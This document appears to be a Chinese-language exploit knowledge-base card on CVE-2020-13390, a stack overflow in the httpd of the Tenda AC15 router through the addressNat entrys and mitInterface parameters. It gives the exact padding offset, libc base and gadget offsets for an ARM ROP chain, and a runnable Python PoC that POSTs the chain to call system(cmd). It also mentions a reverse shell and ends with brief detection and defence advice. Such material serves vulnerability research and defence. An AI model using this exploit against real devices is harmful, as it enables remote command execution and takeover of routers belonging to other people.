---
id: binary-pwn-stack-tenda-ac15-addressnat-entrys-mitinterface-sprintf-arm-rop
title: Tenda AC15 httpd addressNat entrys/mitInterface sprintf 栈溢出：entrys 填 0x317 + 分号补齐，mitInterface 承载 ROP 链调 system（CVE-2020-13390）
type: scenario
domain: binary
path: binary/pwn/stack
technique: tenda-ac15-addressnat-entrys-mitinterface-sprintf-arm-rop
tags:
- pwn
- stack-overflow
- arm
- router
- firmware
- tenda
- httpd
- rop
- ret2libc
- iot
cve:
- CVE-2020-13390
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-18'
affected_versions: Tenda AC6 V1.0 V15.03.05.19_multi_TD01、AC9 V1.0 V15.03.05.19(6318)_CN、AC9 V3.0 V15.03.06.42_multi、AC15 V1.0 V15.03.05.19_multi_TD01、AC18 V15.03.05.19(6318)_CN（原文 CVE 描述；复现固件 US_AC15V1.0BR_V15.03.05.19_multi_TD01）
verification:
  verified_by: verifier-V937
  verified_at: '2026-11-18T00:05:21+08:00'
  notes: 已对照原文及图04核对：CVE-2020-13390 与 /goform/addressNat entrys+mitInterface sprintf 描述一致；fromAddressNat 的 s[bp-318h]、sprintf('%s;%s')、entrys 0x317+分号补齐、mitInterface 承载链与原文 PoC 一致；图04断点 r0='echo hello'/r3=system 证实。affected_versions 按原文 CVE 描述设备列表设置。CVE-2020-13393/13389 原文明确实为堆溢出且无完整链，跳过正确；dedup 与同批/既有 Tenda 卡为不同 CVE/接口/偏移；dup-scan 无涉及
url: /docs/binary/pwn/stack/binary-pwn-stack-tenda-ac15-addressnat-entrys-mitinterface-sprintf-arm-rop/
draft: false
kb_aliases:
- CVE-2020-13390
- fromAddressNat 栈溢出
- addressNat entrys 溢出
- mitInterface 溢出
- Tenda AC15 /goform/addressNat
---

## 一句话结论

Tenda AC15（V15.03.05.19）httpd 的 `POST /goform/addressNat` 把 `entrys` 与 `mitInterface` 用 `sprintf(&s, "%s;%s", entrys, mitInterface)` 拼进 `[bp-318h]` 的栈缓冲区；用 `entrys` 填 `0x318-1` 字节、让 sprintf 插入的 `;` 凑满缓冲区，`mitInterface` 的第一个字节即落在返回地址上，直接放入 ret2libc 链即可执行 `system(cmd)`（CVE-2020-13390）。

## 原理

- **入口**：`fromAddressNat` 用 `sub_2BA8C(v4, "entrys", ...)`、`sub_2BA8C(v4, "mitInterface", ...)` 取表单参数，随后 `sprintf(&s, "%s;%s", entrys, mitInterface)` 写入栈变量。
- **布局**：`char s; // [sp+114h] [bp-318h]`。sprintf 先写 `entrys`，再固定写一个 `;`，最后写 `mitInterface`。因此 `entrys` 长度取 `0x318-1 = 0x317` 时，`;` 恰好占满缓冲区末字节，`mitInterface` 从偏移 `0x318` 开始覆盖保存的返回地址。原文 payload：`entrys='b'*(0x318-1)`，`mitInterface = p32(pop_r3)+p32(system)+p32(mov_r0)+cmd`。
- **无后缀**：`mitInterface` 后不再拼接内容，命令串直接位于链尾；仍可按需加 `;` 保证多命令/空后缀安全。
- **Gadget**：ARM32 uClibc httpd 无 PIE/Canary、NX；qemu-user libc 基址 `0xf659c000`（qemu-system `0x76dab000`），`system=+0x5A270`，`pop {r3,pc}=+0x18298`，`mov r0,sp; blx r3=+0x40cb8`。`sp` 指向 `mitInterface` 中链后的命令串，`mov r0,sp` 后 `blx r3` 调 system。
- **为什么成立**：同批 Tenda CVE 的共性——无栈保护/无 PIE/固定基址 libc，NX 下用 ret2libc 即可；双参数 sprintf 让"填充+分号+链"的组合精确控制返回地址。

## 触发条件

- 目标为受影响 Tenda 固件（原文复现 US_AC15V1.0BR_V15.03.05.19_multi_TD01），Web 管理面可达。
- `/goform/addressNat` 可访问，PoC 携带 `Cookie: password=12345`（管理密码 cookie）。
- `entrys` 可发任意长度（用于填充 0x317 字节），`mitInterface` 承载链与命令。
- 已知对应固件 libc 的 system/gadget 偏移与基址。

## 利用步骤

1. 解包固件，qemu-arm-static chroot 启动 httpd（调试时 `-g 9999` + gdb-multiarch）。
2. IDA 定位 `fromAddressNat`，确认 `sprintf(&s, "%s;%s", entrys, mitInterface)` 与 `s` 的 `[bp-318h]` 栈偏移。
3. cyclic/计算确认填充：`entrys = 'b'*(0x318-1)`，sprintf 的 `;` 补齐第 0x318 字节，链从 `mitInterface` 起始。
4. 构造 `payload = p32(pop_r3) + p32(system) + p32(mov_r0) + cmd`，POST `entrys=<padding>&mitInterface=<payload>`。
5. 在 `blx r3` 处断点验证 r0 指向命令、r3=system；替换 cmd 验证命令执行/反弹 shell。

## PoC

```python
import requests
from pwn import *

cmd = "echo hello"
libc_base = 0xf659c000          # qemu-user；qemu-system 用 0x76dab000
system = libc_base + 0x5A270
mov_r0_ret_r3 = libc_base + 0x40cb8
pop_r3 = libc_base + 0x18298

padding = 'b' * (0x318 - 1)
payload = p32(pop_r3) + p32(system) + p32(mov_r0_ret_r3) + cmd

url = "http://192.168.198.140/goform/addressNat"
cookie = {"Cookie": "password=12345"}
data = {"entrys": padding, "mitInterface": payload}
requests.post(url, cookies=cookie, data=data)
```

原文 qemu 调试断点处 `r0 → 'echo hello'`、`r3 = system`，证明 `system(cmd)` 被调用。

## 变体与关联

- 同批同固件 CVE：`[[binary-pwn-stack-tenda-ac15-setnetcontrollist-list-strcpy-arm-rop]]`（CVE-2020-13394）、`[[binary-pwn-stack-tenda-ac15-setcfm-funcpara1-sprintf-arm-rop]]`（CVE-2020-13392）、`[[binary-pwn-stack-tenda-ac15-setspeedwan-speed-dir-sprintf-arm-rop]]`（CVE-2020-13391）。
- 同设备其他接口栈溢出：SetFirewallCfg（CVE-2023-27021）、SetMacFilterCfg、r7webssecurityhandler。
- 双参数拼接的通用要点：第一个参数控制到"分隔符+第二参数"的起点，第二参数承载链；分隔符本身可用来补齐缓冲区。
- 边界：CVE-2020-13393/13389 实为堆溢出，不能套用本模板。

## 检测与防御

- 厂商：对 `entrys`/`mitInterface` 做长度上限，改用 `snprintf`；开启 PIE/Canary；配置接口加鉴权。
- 部署：管理面仅内网、强口令、升级修复固件。
- 检测：`/goform/addressNat` 超长 `entrys`、`mitInterface` 含二进制 gadget 字节/命令串；设备异常外连与命令执行。
